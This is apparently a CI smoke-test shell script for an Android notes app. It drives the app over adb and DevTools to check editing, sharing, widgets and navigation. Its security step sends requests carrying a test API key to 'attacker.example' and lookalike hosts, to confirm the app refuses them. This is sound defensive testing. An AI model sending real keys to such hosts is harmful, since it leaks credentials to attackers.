#!/bin/bash
# Android emulator smoke test (run by .github/workflows/android-test.yml). Everything is logged to
# android-test/log.txt with screenshots, for reading afterwards; a short list of results at the end
# (PASS/FAIL) makes the job fail if something didn't work, after all steps have run.
OUT=android-test; mkdir -p $OUT
log() { echo "== $*" | tee -a $OUT/log.txt; }
shot() { adb exec-out screencap -p > "$OUT/$1.png"; log "screenshot $1"; }
run() { log "\$ $*"; "$@" 2>&1 | tee -a $OUT/log.txt; }
log "test script started $(date -u +%H:%M:%S); device: $(timeout 20 adb get-state 2>&1)"
# the whole system log, from the start (the emulator's log buffer is too small to read afterwards)
timeout 30 adb logcat -c || log "!! clearing the system log timed out"
adb logcat -v threadtime > $OUT/logcat.txt 2>&1 &
LOGCAT=$!
# is the app still running, and what is on top?
alive() { log "app pid: '$(adb shell pidof "$PKG" | tr -d '\r')' top: $(adb shell dumpsys activity activities | tr -d '\r' | grep -m1 -o 'topResumedActivity=[^}]*' )"; }
# attach the DevTools forward to the app's current process (after a restart too)
connect() {
  PID=$(adb shell pidof "$PKG" | tr -d '\r' | awk '{print $1}')
  SOCK=$(adb shell cat /proc/net/unix | tr -d '\r' | grep -o "webview_devtools_remote_$PID" | head -1)
  log "pid $PID devtools socket: ${SOCK:-none}"
  [ -n "$SOCK" ] && adb forward tcp:9222 "localabstract:$SOCK" >/dev/null
}
# if the app is gone, note it and start it again so the remaining checks still run
ensure_app() {
  if [ -z "$(adb shell pidof "$PKG" | tr -d '\r')" ]; then
    log "!! the app was not running: starting it again"
    run adb shell am start -W -n "$PKG/.MainActivity"
    sleep 8
    connect
  fi
}

APK=$(ls apk/*.apk | head -1)
run adb install -r "$APK"
PKG=$(adb shell pm list packages | tr -d '\r' | sed 's/^package://' | grep -i leanoutliner | head -1)
log "package: $PKG"
TODAY=$(python3 scripts/make_test_vault.py /tmp/vault)
log "today's journal: $TODAY"
run adb push /tmp/vault /sdcard/
run adb shell ls /sdcard/vault /sdcard/vault/Diary

# 1. first start without file access: the welcome screen explains and offers a button (no automatic jump)
run adb shell am start -W -n "$PKG/.MainActivity"
sleep 10; shot 01-first-start-explains-access
run python3 scripts/ui_tap.py "Open the setting"
sleep 4; shot 02-android-all-files-access
run adb shell appops set --uid "$PKG" MANAGE_EXTERNAL_STORAGE allow
run adb shell input keyevent KEYCODE_BACK
sleep 5; shot 03-back-in-app-welcome

# 2. drive the page over the DevTools protocol (debug build only)
connect
CDP="timeout 120 node scripts/android_cdp.mjs" # (never waits forever: a stuck step must not eat the whole run)
if [ -n "$SOCK" ]; then
  # (the welcome screen first: "Open an existing notes folder" shows the folder picker)
  run $CDP eval "(async () => { const s = (ms) => new Promise(r => setTimeout(r, ms)); const w = document.querySelector('[data-w=open]'); if (w) { w.click(); await s(1500); } const b = [...document.querySelectorAll('.picker li button')].find(x => x.textContent.trim().startsWith('vault')); if (!b) return 'no vault folder listed: ' + (document.querySelector('#main')?.innerText || '').slice(0, 400); b.click(); await s(1000); const u = document.querySelector('.picker [data-use]'); if (!u || u.disabled) return 'Use this folder is disabled'; u.click(); await s(3000); return { hash: location.hash, days: [...document.querySelectorAll('.sheet .page-title')].map(e => e.textContent), err: document.querySelector('.err')?.textContent || null }; })()"
else
  log "no DevTools socket; tapping through the welcome screen and the picker instead"
  run python3 scripts/ui_tap.py "Open an existing notes folder"; sleep 2
  run python3 scripts/ui_tap.py vault; sleep 2
  run python3 scripts/ui_tap.py "Use this folder"; sleep 4
fi
for i in 1 2 3 4 5 6; do sleep 1; alive; done
shot 04-journals
ensure_app
# 2b. scrolling down the journals keeps loading older days (like Logseq)
if [ -n "$SOCK" ]; then
  BEFORE=$($CDP eval "document.querySelectorAll('.sheet').length" | tr -d '\r')
  # swipe up the middle of the screen, from 80% to 25% of its height (whatever size the emulator is)
  read -r SW SH <<< "$(adb shell wm size | grep -o '[0-9]*x[0-9]*' | tail -1 | tr 'x' ' ')"
  SW=${SW:-320}; SH=${SH:-640}
  for i in 1 2 3 4 5 6 7 8 9 10; do adb shell input swipe $((SW / 2)) $((SH * 8 / 10)) $((SW / 2)) $((SH / 4)) 250; sleep 1; done
  sleep 2; shot 04b-journals-scrolled
  AFTER=$($CDP eval "document.querySelectorAll('.sheet').length" | tr -d '\r')
  log "journal days shown: $BEFORE before scrolling, $AFTER after"
  run $CDP eval "(async () => { window.scrollTo(0, 0); await new Promise(r => setTimeout(r, 500)); return { sched: document.querySelector('.sched')?.innerText.slice(0, 200) || null }; })()"
  sleep 1; shot 04c-today-scheduled
fi

# 2c. (the outside review's claim 1) an AI key goes only to its own service: a test key for Claude
#     sent with a request to another address is refused before anything leaves the phone; an
#     "Other" key is kept only with its https address, and goes only there (not to an address that
#     merely starts like it). The keys are test words, removed again at the end.
if [ -n "$SOCK" ]; then
  AIKEYS=$($CDP eval "(async () => { const L = window.LeanAndroid; if (!L?.aiSend) return 'no bridge'; const ask = (service, req) => new Promise((resolve) => { const id = 'test-' + Math.random().toString(36).slice(2); const on = (e) => { const d = JSON.parse(e.detail); if (d.id !== id) return; document.removeEventListener('lean-ai', on); resolve(d); }; document.addEventListener('lean-ai', on); L.aiSend(id, service, JSON.stringify(req)); setTimeout(() => resolve({ error: 'no answer' }), 20000); }); const body = JSON.stringify({ model: 'x', messages: [] }); const out = {}; out.setClaude = L.aiKeySet('claude', 'sk-ant-test-not-a-real-key'); out.foreign = await ask('claude', { url: 'https://attacker.example/v1/messages', method: 'POST', headers: [['x-api-key', 'page-key']], body, key_required: true }); out.lookalike = await ask('claude', { url: 'https://api.anthropic.com.attacker.example/v1/messages', method: 'POST', headers: [], body, key_required: true }); out.otherNoBase = L.aiKeySetFor ? L.aiKeySetFor('other', 'test-other-key', '') : 'no aiKeySetFor'; out.otherHttp = L.aiKeySetFor ? L.aiKeySetFor('other', 'test-other-key', 'http://llm.example/v1') : 'no aiKeySetFor'; out.otherSet = L.aiKeySetFor ? L.aiKeySetFor('other', 'test-other-key', 'https://llm.example/v1') : 'no aiKeySetFor'; out.otherElsewhere = await ask('other', { url: 'https://attacker.example/v1/chat/completions', method: 'POST', headers: [], body, key_required: true }); out.otherAt = await ask('other', { url: 'https://llm.example/v1@attacker.example/chat/completions', method: 'POST', headers: [], body, key_required: true }); L.aiKeySet('claude', ''); L.aiKeySetFor && L.aiKeySetFor('other', '', ''); out.removed = !L.aiKeyHas('claude') && !L.aiKeyHas('other'); return out; })()" | tr -d '\r')
  log "AI keys: $AIKEYS"
fi
ensure_app

# 2d. (the outside review's claim 2) a video in the notes never plays in a frame inside the app on the
#     phone: a frame from another site could reach the app's bridge (window.LeanAndroid). Played,
#     it opens outside the app instead; the test then brings the app back.
if [ -n "$SOCK" ]; then
  VIDEO=$($CDP eval "(async () => { const m = await import('./render.js'); const el = document.createElement('span'); el.className = 'yt'; el.dataset.yt = 'aqz-KE-bpKQ'; el.dataset.start = '0'; document.body.append(el); m.playVideo(el); await new Promise(r => setTimeout(r, 1500)); const frames = [...document.querySelectorAll('iframe')].map(f => f.src); el.remove(); return { frames: frames.length, srcs: frames.slice(0, 3) }; })()" | tr -d '\r')
  log "a video played on the phone: $VIDEO"
  sleep 2; shot 04d-video-played; alive
  run adb shell am start -W -n "$PKG/.MainActivity"
  sleep 3; connect
fi

ensure_app
# 3. edit: tap a block (opens the keyboard + toolbar), type, let autosave run
run python3 scripts/ui_tap.py "cold-proving"
sleep 2
run adb shell input keyevent KEYCODE_MOVE_END
run adb shell input text "%styped%son%sandroid"
sleep 2; shot 05-editing-keyboard
sleep 2
log "today's file after typing:"
run adb shell "cat '/sdcard/vault/Diary/$TODAY.md'"

# 3a. (Build 39, he asked twice) the editing toolbar's date button with a real finger: a second press closes
# its menu (Today / Tomorrow / …), a third opens it again; the note stays open throughout
DATEPRESS=""
if [ -n "$SOCK" ]; then
  DATEAT=$($CDP eval "(() => { const b = document.querySelector('#toolbar [data-t=\"date\"]'); if (!b) return null; const r = b.getBoundingClientRect(); return { x: r.left + r.width / 2, y: r.top + r.height / 2, dpr: devicePixelRatio }; })()" | tr -d '\r')
  log "the toolbar's date button: $DATEAT"
  XY=$(python3 - "$DATEAT" <<'PY'
import json, re, subprocess, sys
try: p = json.loads(sys.argv[1])
except Exception: p = None
if not p: print(''); sys.exit()
subprocess.run(["adb", "shell", "uiautomator", "dump", "/sdcard/ui.xml"], capture_output=True)
xml = subprocess.run(["adb", "shell", "cat", "/sdcard/ui.xml"], capture_output=True, text=True).stdout
m = re.search(r'class="android\.webkit\.WebView"[^>]*bounds="\[(\d+),(\d+)\]', xml)
x0, y0 = (int(m.group(1)), int(m.group(2))) if m else (0, 0)
print(round(x0 + p["x"] * p["dpr"]), round(y0 + p["y"] * p["dpr"]))
PY
)
  if [ -n "$XY" ]; then
    for k in 1 2 3 4; do
      adb shell input tap $XY; sleep 1.2
      DATEPRESS="$DATEPRESS$($CDP eval "document.querySelectorAll('.pop.tb-menu').length + ':' + document.querySelectorAll('textarea.ed').length" | tr -d '\r\"') "
    done
  fi
  log "the date menu after each of four presses (menus:editing boxes): $DATEPRESS"
  $CDP eval "document.querySelectorAll('.pop.tb-menu').length && document.dispatchEvent(new KeyboardEvent('keydown', { key: 'Escape', bubbles: true }))" >/dev/null 2>&1
fi

ensure_app
# 3b. the round "+" (phones): a new note at the end of today's journal, the keyboard up, typing goes in
if [ -n "$SOCK" ]; then
  run $CDP eval "(async () => { const a = window.leanApp; a.outlines.forEach((o) => { o.stopEdit(); o.clearSel(); }); document.activeElement?.blur(); a.updateToolbar(); a.go('journals'); await new Promise(r => setTimeout(r, 1500)); window.scrollTo(0, 0); return { plus: !!document.querySelector('#addnote:not([hidden])') }; })()"
  sleep 2 # (the keyboard goes down meanwhile; to the top again after that, then where the + is, in page pixels)
  PLUSAT=$($CDP eval "(async () => { window.scrollTo(0, 0); await new Promise(r => setTimeout(r, 500)); window.scrollTo(0, 0); const b = document.querySelector('#addnote'), r = b.getBoundingClientRect(); return { shown: getComputedStyle(b).display !== 'none', x: r.left + r.width / 2, y: r.top + r.height / 2, dpr: devicePixelRatio, top: scrollY }; })()" | tr -d '\r')
  log "the + on the page: $PLUSAT"
  sleep 1
  # by its name; else by its place (the page's pixels, from the web view's place on the screen)
  python3 scripts/ui_tap.py "add a note" --exact 2>&1 | tee -a $OUT/log.txt | grep -q tapped || python3 - "$PLUSAT" <<'PY' 2>&1 | tee -a $OUT/log.txt
import json, re, subprocess, sys
p = json.loads(sys.argv[1])
subprocess.run(["adb", "shell", "uiautomator", "dump", "/sdcard/ui.xml"], capture_output=True)
xml = subprocess.run(["adb", "shell", "cat", "/sdcard/ui.xml"], capture_output=True, text=True).stdout
m = re.search(r'class="android\.webkit\.WebView"[^>]*bounds="\[(\d+),(\d+)\]', xml)
x0, y0 = (int(m.group(1)), int(m.group(2))) if m else (0, 0)
x, y = round(x0 + p["x"] * p["dpr"]), round(y0 + p["y"] * p["dpr"])
subprocess.run(["adb", "shell", "input", "tap", str(x), str(y)])
print(f"tapped the + by its place at {x},{y} (web view from {x0},{y0}; shown: {p['shown']})")
PY
  sleep 2
  PLUSKB=$(adb shell dumpsys input_method | tr -d '\r' | grep -m1 -o -E 'mInputShown=[a-z]+')
  log "keyboard after the +: $PLUSKB"
  run adb shell input text "from%sthe%splus"
  sleep 3; shot 05b-plus-button
fi

ensure_app
# 3c. the keyboard comes up over the page as search, the commands and a dialog open, and the page keeps its height:
# it stuttered as it got shorter then (Dec 30; ui/dom.js keepAbove). In a note the page ends at the keyboard, its
# toolbar above it. First with the page saying nothing (as in 0.9.0): that must show the change of height
KEEPS=""; SILENT=""; INNOTE=""; GONE=""
if [ -n "$SOCK" ]; then
  shown() { adb shell dumpsys input_method | tr -d '\r' | grep -m1 -o -E 'mInputShown=[a-z]+' | cut -d= -f2; }
  page() { $CDP eval "$1" 2>/dev/null | tr -d '\r"'; }
  # (things move, as on his phone: the emulator is started with movements off)
  moves() { for k in window_animation_scale transition_animation_scale animator_duration_scale; do adb shell settings put global $k $1; done; }
  again() { adb shell am force-stop "$PKG"; adb shell am start -W -n "$PKG/.MainActivity" >/dev/null; sleep 7; connect; }
  # every frame for 1.5 s after a press: the page's height, and how wide the window is by then. (And the list as long as on a
  # phone: the emulator says it has a mouse, and app.css goes by that)
  FILM="(() => { window.film = []; const go = () => { const t0 = performance.now(), f = []; window.film.push(f); (function next() { const w = [...document.querySelectorAll('.search-box, .modal')].find((e) => e.getClientRects().length); f.push([Math.round(performance.now() - t0), innerHeight, w ? Math.round(w.getBoundingClientRect().width) : 0]); if (performance.now() - t0 < 1500) requestAnimationFrame(next); })(); }; window.filmNow = go; addEventListener('click', go, true); const phone = new CSSStyleSheet(); phone.replaceSync('.results { max-height: calc(var(--sb-vh, 1vh) * 22) !important; }'); document.adoptedStyleSheets.push(phone); return innerHeight; })()"
  frames() { page "window.film.map((f) => f.length + ' frames, the longest wait ' + Math.max(...f.slice(1).map((x, i) => x[0] - f[i][0])) + ' ms: ' + f.filter((x, i) => i < 45 || i % 9 === 0).map((x) => x.join('/')).join(' ')).join(' | ')"; }
  heights() { page "(() => { const f = window.film.splice(0); return [...new Set(f.flatMap((x) => x.map((y) => y[1])))].join(' '); })()"; }
  shut() { page "window.filmNow(); window.leanApp.sbox.close(); document.querySelector('.modal [data-v=\"0\"]')?.click(); 1" >/dev/null; sleep 2; }
  # (before each: the app started again if it is gone, the film ready, the page silent if asked)
  ready() { if [ -z "$(adb shell pidof "$PKG" | tr -d '\r')" ]; then log "!! the app was gone after: $2 ($1)" >&2; GONE="$GONE $2/$1"; again >&2; fi
    [ "$(page "!!window.film")" = true ] || page "$FILM" >/dev/null
    page "window.said ??= window.LeanKeyboard; window.LeanKeyboard = $([ "$1" = before ] && echo '{ over() {} }' || echo window.said); window.film.length = 0" >/dev/null; }
  # a finger on what the page finds, by its place: uiautomator's way reads the whole page first
  tap_at() { local at; at=$(page "(() => { const e = [...document.querySelectorAll('$1')].find((x) => x.getClientRects().length); if (!e) return ''; const r = e.getBoundingClientRect(); return Math.round((r.x + r.width / 2) * devicePixelRatio) + ' ' + Math.round((r.y + r.height / 2 + screen.height - innerHeight) * devicePixelRatio); })()"); log "tapped $1 at $at" >&2; adb shell input tap $at; }
  # opens the three one after another: which of them the keyboard came for, and the heights the page had
  three() { local said="" name=$1
    ready $name start; run python3 scripts/ui_tap.py "search" --exact >&2; sleep 2
    said="search $(shown)"; shot 05c-search-$name >&2; log "$name, search opens (ms/page height/window width): $(frames)" >&2; shut; said="$said $(heights)"
    ready $name search; run python3 scripts/ui_tap.py "menu" --exact >&2; sleep 1.5; page "window.film.length = 0" >/dev/null; run python3 scripts/ui_tap.py "commands" >&2; sleep 2
    said="$said, commands $(shown)"; shot 05d-commands-$name >&2; log "$name, the commands open: $(frames)" >&2; shut; said="$said $(heights)"
    ready $name commands; page "window.filmNow(); import('./popups.js').then((m) => { m.promptBox({ title: 'Rename', value: 'x' }); window.LeanAndroid.showKeyboard(); })" >/dev/null; sleep 2
    said="$said, dialog $(shown)"; shot 05e-dialog-$name >&2; log "$name, a dialog opens: $(frames)" >&2; shut; echo "$said $(heights)"
  }
  # (for finding out: does the app live through its commands opened in these ways?)
  lives() { sleep 3; log "ways: $1: $([ -n "$(adb shell pidof "$PKG" | tr -d '\r')" ] && echo lives || echo CRASHED), $(page "document.querySelector('.search-box')?.className + ' ' + innerHeight")"; again; }
  moves 1; again
  tap_at '#topbar [data-a="menu"]'; sleep 1.5; tap_at .cmd-btn; lives "fingers, nothing read the page"
  page "leanApp.openCommands(); LeanAndroid.showKeyboard(); 1"; lives "by itself, nothing read the page"
  run python3 scripts/ui_tap.py "nothing like this"; page "leanApp.openCommands(); LeanAndroid.showKeyboard(); 1"; lives "by itself, the page was read"
  run python3 scripts/ui_tap.py "nothing like this"; tap_at '#topbar [data-a="menu"]'; sleep 1.5; tap_at .cmd-btn; lives "fingers, the page was read before"
  tap_at '#topbar [data-a="menu"]'; sleep 1.5; page "document.querySelector('.cmd-btn').click(); 1"; lives "the button without a finger, nothing read the page"
  tap_at '#topbar [data-a="menu"]'; sleep 1.5; tap_at '#side .searchbtn'; lives "search from the menu, nothing read the page"
  ready after start; REST=$(page innerHeight); log "things move: $(page "matchMedia('(prefers-reduced-motion: no-preference)').matches")"
  adb shell screenrecord --time-limit 180 /sdcard/keyboard.mp4 & RECORD=$!
  SILENT=$(three before); log "the page saying nothing (at rest $REST; keyboard and heights): $SILENT"; alive
  KEEPS=$(three after); log "the page saying how far down its window goes: $KEEPS"; alive
  run python3 scripts/ui_tap.py "cold-proving"; sleep 2; shot 05f-note-keyboard
  INNOTE="$(shown) $(page "innerHeight + ' ' + Math.round(document.querySelector('#toolbar').getBoundingClientRect().bottom)")"
  log "a note is written in (keyboard, the page's height, where its toolbar ends): $INNOTE"
  adb shell pkill -INT screenrecord; wait $RECORD; adb pull /sdcard/keyboard.mp4 $OUT/keyboard.mp4 >/dev/null 2>&1
  moves 0; again
fi

ensure_app
# 4. a page with linked references, in another look
if [ -n "$SOCK" ]; then
  run $CDP eval "(async () => { const a = window.leanApp; a.setSkin('calm'); a.go('page', 'Sourdough Bread'); await new Promise(r => setTimeout(r, 2000)); return { title: document.querySelector('h1.page-title')?.textContent, refs: document.querySelectorAll('.refgrp').length, blocks: document.querySelectorAll('.outline .blk').length }; })()"
  sleep 1; shot 06-page-calm
  run $CDP eval "(async () => { window.leanApp.setSkin('sticker'); window.leanApp.go('journals'); await new Promise(r => setTimeout(r, 2000)); return document.querySelectorAll('.sheet').length; })()"
  sleep 1; shot 07-journals-sticker
fi

# 5. share text from another app into today's journal
run adb shell am start -n "$PKG/.QuickCaptureActivity" -a android.intent.action.SEND -t text/plain --es android.intent.extra.TEXT "'Shared from another app'"
sleep 4; shot 08-quick-capture
run python3 scripts/ui_tap.py Add --exact
sleep 3; shot 09-after-add
log "today's file after sharing:"
run adb shell "cat '/sdcard/vault/Diary/$TODAY.md'"

log "the capture page after sharing:"
run adb shell "cat '/sdcard/vault/pages/quick capture.md'"

# 5b. "Add to thinky" over selected text (Build 37): no window, the words go to the usual place
#     as plain words
run adb shell am start -n "$PKG/.SelectionCaptureActivity" -a android.intent.action.PROCESS_TEXT -t text/plain --es android.intent.extra.PROCESS_TEXT "'Selected words [[Not A Link]] #nottag'"
sleep 4; shot 09b-selected
SELECTED=$(adb shell "cat '/sdcard/vault/Diary/$TODAY.md' '/sdcard/vault/pages/quick capture.md' 2>/dev/null" | tr -d '\r' | grep 'Selected words' || true)
log "the selected words: $SELECTED"

# 5d. (the outside review's claim 11a) other apps can start "Add to thinky" too, so only Android's
#     text-menu request counts, at most 20,000 characters, and at most ten a minute
run adb shell am start -n "$PKG/.SelectionCaptureActivity" --es android.intent.extra.PROCESS_TEXT "'Unasked words from no menu'"
sleep 2
# (20,001 characters: sent from a script on the phone, as a command line that long may not fit adb's)
python3 -c "import sys; print(\"am start -n '$PKG/.SelectionCaptureActivity' -a android.intent.action.PROCESS_TEXT -t text/plain --es android.intent.extra.PROCESS_TEXT 'Toolong\" + 'x' * 19994 + \"'\")" > /tmp/long.sh
run adb push /tmp/long.sh /data/local/tmp/long.sh
run adb shell sh /data/local/tmp/long.sh
sleep 2
for i in 1 2 3 4 5 6 7 8 9 10 11 12; do
  adb shell am start -n "$PKG/.SelectionCaptureActivity" -a android.intent.action.PROCESS_TEXT -t text/plain --es android.intent.extra.PROCESS_TEXT "'Burst selection $i'" >/dev/null 2>&1
  sleep 0.2
done
sleep 5; shot 09c-selection-burst
PICKED=$(adb shell "cat '/sdcard/vault/Diary/$TODAY.md' '/sdcard/vault/pages/quick capture.md' 2>/dev/null" | tr -d '\r')
NBURST=$(echo "$PICKED" | grep -c 'Burst selection' || true)
log "selections from the burst that were added: $NBURST of 12"

# 5c. a web page shared whose passages are already in the notes (Build 46): the pop-up lists them,
#     read only (nothing is added: closed with Back)
printf 'source:: [How Bread Rises · Kitchen Weekly](https://www.kitchenweekly.org/how-bread-rises/)\n\n- [[October 29th, 2026]]\n\t- Dough needs **warm air** before it rises. [↗](https://www.kitchenweekly.org/how-bread-rises/#:~:text=Dough)\n\t- The second passage worth keeping.\n' > /tmp/bread.md
run adb push /tmp/bread.md "/sdcard/vault/pages/How Bread Rises.md"
run adb shell am start -n "$PKG/.QuickCaptureActivity" -a android.intent.action.SEND -t text/plain --es android.intent.extra.SUBJECT "'How Bread Rises'" --es android.intent.extra.TEXT "'https://kitchenweekly.org/how-bread-rises?utm_source=share'"
sleep 5; shot 09c-share-kept
adb shell uiautomator dump /sdcard/qc-kept.xml >/dev/null 2>&1; adb shell cat /sdcard/qc-kept.xml > $OUT/qc-kept.xml
KEPT=$(grep -o 'text="[^"]*" resource-id="[^"]*qc_kept"' $OUT/qc-kept.xml | head -1)
log "the pop-up's kept passages: $KEPT"
for i in 1 2 3; do
  adb shell dumpsys activity activities | tr -d '\r' | grep -m1 'topResumedActivity' | grep -q QuickCaptureActivity || break
  adb shell input keyevent KEYCODE_BACK; sleep 1
done

# 6. share a picture: copied into assets/ and linked; then shown in the app
python3 -c "
import struct, zlib
def chunk(t, d): return struct.pack('>I', len(d)) + t + d + struct.pack('>I', zlib.crc32(t + d) & 0xffffffff)
raw = b''.join(b'\x00' + bytes([200, 60, 40] * 32) for _ in range(32))
png = b'\x89PNG\r\n\x1a\n' + chunk(b'IHDR', struct.pack('>IIBBBBB', 32, 32, 8, 2, 0, 0, 0)) + chunk(b'IDAT', zlib.compress(raw)) + chunk(b'IEND', b'')
open('/tmp/shared.png', 'wb').write(png)
"
run adb push /tmp/shared.png /sdcard/Pictures/shared.png
# shared the way a gallery app does: a content:// address from the phone's picture library (the
# pop-up refuses file:// addresses: it would open them with the app's own rights)
adb shell am broadcast -a android.intent.action.MEDIA_SCANNER_SCAN_FILE -d file:///sdcard/Pictures/shared.png >/dev/null 2>&1
SHARE_URI=""
for i in 1 2 3 4 5 6 7 8 9 10; do
  ID=$(adb shell content query --uri content://media/external/images/media --projection _id --where "_display_name=\'shared.png\'" 2>/dev/null | tr -d '\r' | grep -o '_id=[0-9]*' | head -1 | cut -d= -f2)
  [ -n "$ID" ] && { SHARE_URI="content://media/external/images/media/$ID"; break; }
  sleep 1
done
log "the shared picture's address: $SHARE_URI"
run adb shell am start -n "$PKG/.QuickCaptureActivity" -a android.intent.action.SEND -t image/png --eu android.intent.extra.STREAM "$SHARE_URI" --es android.intent.extra.TEXT "'Words with the picture'" # (with words, as a web page's picture has)
sleep 4; shot 10-share-picture
run python3 scripts/ui_tap.py Add --exact
sleep 3
# the same picture shared again: a file of its own, the first never written over
run adb shell am start -n "$PKG/.QuickCaptureActivity" -a android.intent.action.SEND -t image/png --eu android.intent.extra.STREAM "$SHARE_URI"
sleep 4
run python3 scripts/ui_tap.py Add --exact
sleep 3
# a file:// address (another app pointing the pop-up at a file) is refused: no picture shown
run adb push /tmp/shared.png /sdcard/Download/shared.png
run adb shell am start -n "$PKG/.QuickCaptureActivity" -a android.intent.action.SEND -t image/png --eu android.intent.extra.STREAM file:///sdcard/Download/shared.png
sleep 3
adb shell uiautomator dump /sdcard/ui-fileshare.xml >/dev/null 2>&1; adb exec-out cat /sdcard/ui-fileshare.xml > $OUT/ui-fileshare.xml 2>/dev/null
shot 10b-file-share-refused
# close the pop-up (it always shows since Build 34: Back first closes its keyboard, then the pop-up)
for i in 1 2 3; do
  adb shell dumpsys activity activities | tr -d '\r' | grep -m1 'topResumedActivity' | grep -q QuickCaptureActivity || break
  adb shell input keyevent KEYCODE_BACK; sleep 1
done
run adb shell ls -l /sdcard/vault/assets
run adb shell "cat '/sdcard/vault/pages/quick capture.md'"
ensure_app
if [ -n "$SOCK" ]; then
  run $CDP eval "(async () => { const s = (ms) => new Promise(r => setTimeout(r, ms)); await window.leanApp.rescan(); window.leanApp.go('page', 'quick capture'); await s(2500); const im = document.querySelector('.outline img'); return { blocks: [...document.querySelectorAll('.outline .bc')].map(e => e.textContent.slice(0, 80)), img: im ? { src: im.getAttribute('src'), loaded: im.complete && im.naturalWidth > 0 } : null }; })()"
  sleep 1; shot 11-picture-in-app

  # 7. the look picker in the phone's drawer
  LOOKS=$($CDP eval "(async () => { const s = (ms) => new Promise(r => setTimeout(r, ms)); document.querySelector('#topbar [data-a=menu]').click(); await s(600); document.querySelector('#side [data-a=looks]').click(); await s(600); const p = document.querySelector('.pop.looks'); if (!p) return 'no list'; const r = p.getBoundingClientRect(); return { rows: p.querySelectorAll('[data-look]').length, top: Math.round(r.top), bottom: Math.round(r.bottom), height: innerHeight }; })()" | tr -d '\r')
  log "look list: $LOOKS"
  sleep 1; shot 12-look-picker
  run $CDP eval "(async () => { document.querySelector('.pop.looks [data-look=plain]')?.click(); await new Promise(r => setTimeout(r, 500)); document.dispatchEvent(new KeyboardEvent('keydown', { key: 'Escape' })); document.body.classList.remove('drawer'); return document.documentElement.dataset.skin; })()"

  # 7b. the widgets follow the look, light and dark ones: for each look, the journal widget's
  #     background, title, "+", empty line and a note's row, and the one-tap "+" (drawn), as the
  #     test-build-only LeanAndroid.testWidgetColors() makes them from the same RemoteViews the home
  #     screen gets, against the look's own colours (--surface, --ink, --ink-faint, --accent)
  WIDGET=$($CDP eval "(async () => { const s = (ms) => new Promise(r => setTimeout(r, ms)); const out = []; for (const id of ['plainnight', 'plainteal', 'paper', 'calm', 'plain']) { window.leanApp.setSkin(id); await s(500); const css = getComputedStyle(document.documentElement); const want = (k) => css.getPropertyValue(k).trim().toLowerCase(); out.push({ id, want: { bg: want('--surface'), ink: want('--ink'), faint: want('--ink-faint'), accent: want('--accent') }, got: JSON.parse(window.LeanAndroid.testWidgetColors()) }); } return out; })()" | tr -d '\r')
  log "widget colours, per look: $WIDGET"

  # 7c. the journal widget draws notes as the app does (Build 46): a note's formatting, put through a
  #     real row's RemoteViews by the test-build-only LeanAndroid.testWidgetText(), in the Plain look
  #     7b ended on, against that look's link colour
  #     (a small picture in the notes folder for the picture note: the test pushes it, it isn't in the sample)
  python3 -c "
import struct, zlib
def chunk(t, d): return struct.pack('>I', len(d)) + t + d + struct.pack('>I', zlib.crc32(t + d) & 0xffffffff)
raw = b''.join(b'\x00' + bytes([40, 120, 200] * 48) for _ in range(24))
open('/tmp/dot.png', 'wb').write(b'\x89PNG\r\n\x1a\n' + chunk(b'IHDR', struct.pack('>IIBBBBB', 48, 24, 8, 2, 0, 0, 0)) + chunk(b'IDAT', zlib.compress(raw)) + chunk(b'IEND', b''))
"
  run adb push /tmp/dot.png /sdcard/vault/assets/dot.png
  WTEXT=$($CDP eval "(() => { const t = (n) => JSON.parse(window.LeanAndroid.testWidgetText(n)); const p = document.createElement('i'); p.style.color = 'var(--link)'; document.body.append(p); const link = '#' + (getComputedStyle(p).color.match(/[0-9.]+/g) || []).slice(0, 3).map((x) => Math.round(+x).toString(16).padStart(2, '0')).join(''); p.remove(); return JSON.stringify({ link, a: t('TODO **bold** and *it* ~~gone~~ ==lit== \`code\` [[Sourdough Bread]] #baking [site](https://example.com) \$x^2\$'), b: t('DONE finished [[Tasks]]'), c: t('## A heading'), d: t('A picture ![dot](../assets/dot.png)'), e: t('CANCELED dropped'), f: t('a link ![away](https://example.com/x.png) here') }); })()" | tr -d '\r')
  log "widget text: $WTEXT"

  # 8. Android's back button goes back inside the app
  run $CDP eval "(async () => { const s = (ms) => new Promise(r => setTimeout(r, ms)); window.leanApp.go('journals'); await s(1000); window.leanApp.go('page', 'Sourdough Bread'); await s(1500); return location.hash; })()"
  run adb shell input keyevent KEYCODE_BACK
  sleep 2; shot 13-after-back
  BACKHASH=$($CDP eval "location.hash" | tr -d '\r')
  log "hash after Back: $BACKHASH"

  # 9. print / save as PDF opens Android's print screen
  run $CDP eval "window.LeanAndroid.print('Sourdough Bread'); 'asked'"
  sleep 5; shot 14-print-screen
  run adb shell input keyevent KEYCODE_BACK
  sleep 2

  # 10. Back closes what's open first (here the menu drawer) and stays on the page; with nothing
  #     open it goes back a page; at the start it leaves the app (to the home screen), still running
  ensure_app
  run $CDP eval "(async () => { const s = (ms) => new Promise(r => setTimeout(r, ms)); window.leanApp.go('journals'); await s(1000); window.leanApp.go('page', 'Sourdough Bread'); await s(1500); document.querySelector('#topbar [data-a=menu]').click(); await s(600); return document.body.classList.contains('drawer'); })()"
  sleep 1; shot 15-drawer-open
  run adb shell input keyevent KEYCODE_BACK
  sleep 2; shot 16-after-back-drawer
  DRAWER=$($CDP eval "({ drawer: document.body.classList.contains('drawer'), hash: decodeURIComponent(location.hash) })" | tr -d '\r')
  log "after Back with the menu drawer open: $DRAWER"
  run $CDP eval "(async () => { history.go(-window.leanApp.histN); await new Promise(r => setTimeout(r, 1500)); return { n: window.leanApp.histN, hash: location.hash }; })()"
  run adb shell input keyevent KEYCODE_BACK
  sleep 3; shot 17-after-back-at-start
  TOP=$(adb shell dumpsys activity activities | tr -d '\r' | grep -m1 -o 'topResumedActivity=[^}]*')
  log "after Back at the start: $TOP"
  LEFT=$(adb shell pidof "$PKG" | tr -d '\r') # (step 13 stops and restarts the app on purpose)
fi

# 11. one-click update (Settings → About → "Update now"), the real thing: Android's "Install unknown
#     apps" screen first; once allowed, the newest release is downloaded from the public repo's
#     releases (skipped before its first, Build 34) and checked (this test build is 0.1.0, so any release is newer). The release is signed
#     with the real key and this test build with a debug key, so the app itself must refuse it, before
#     Android's installer: a release with a thinky-apk.sig (after Build 55) passes that file's check (the
#     test build holds the real update key, android-test.yml) and is refused as "not signed like this
#     app"; an older release has no such file and is refused for that. Then the steps after a good download (a test-build-only path hands Android's
#     installer the app's own APK): Android asks to go ahead, the test cancels, and the app says so.
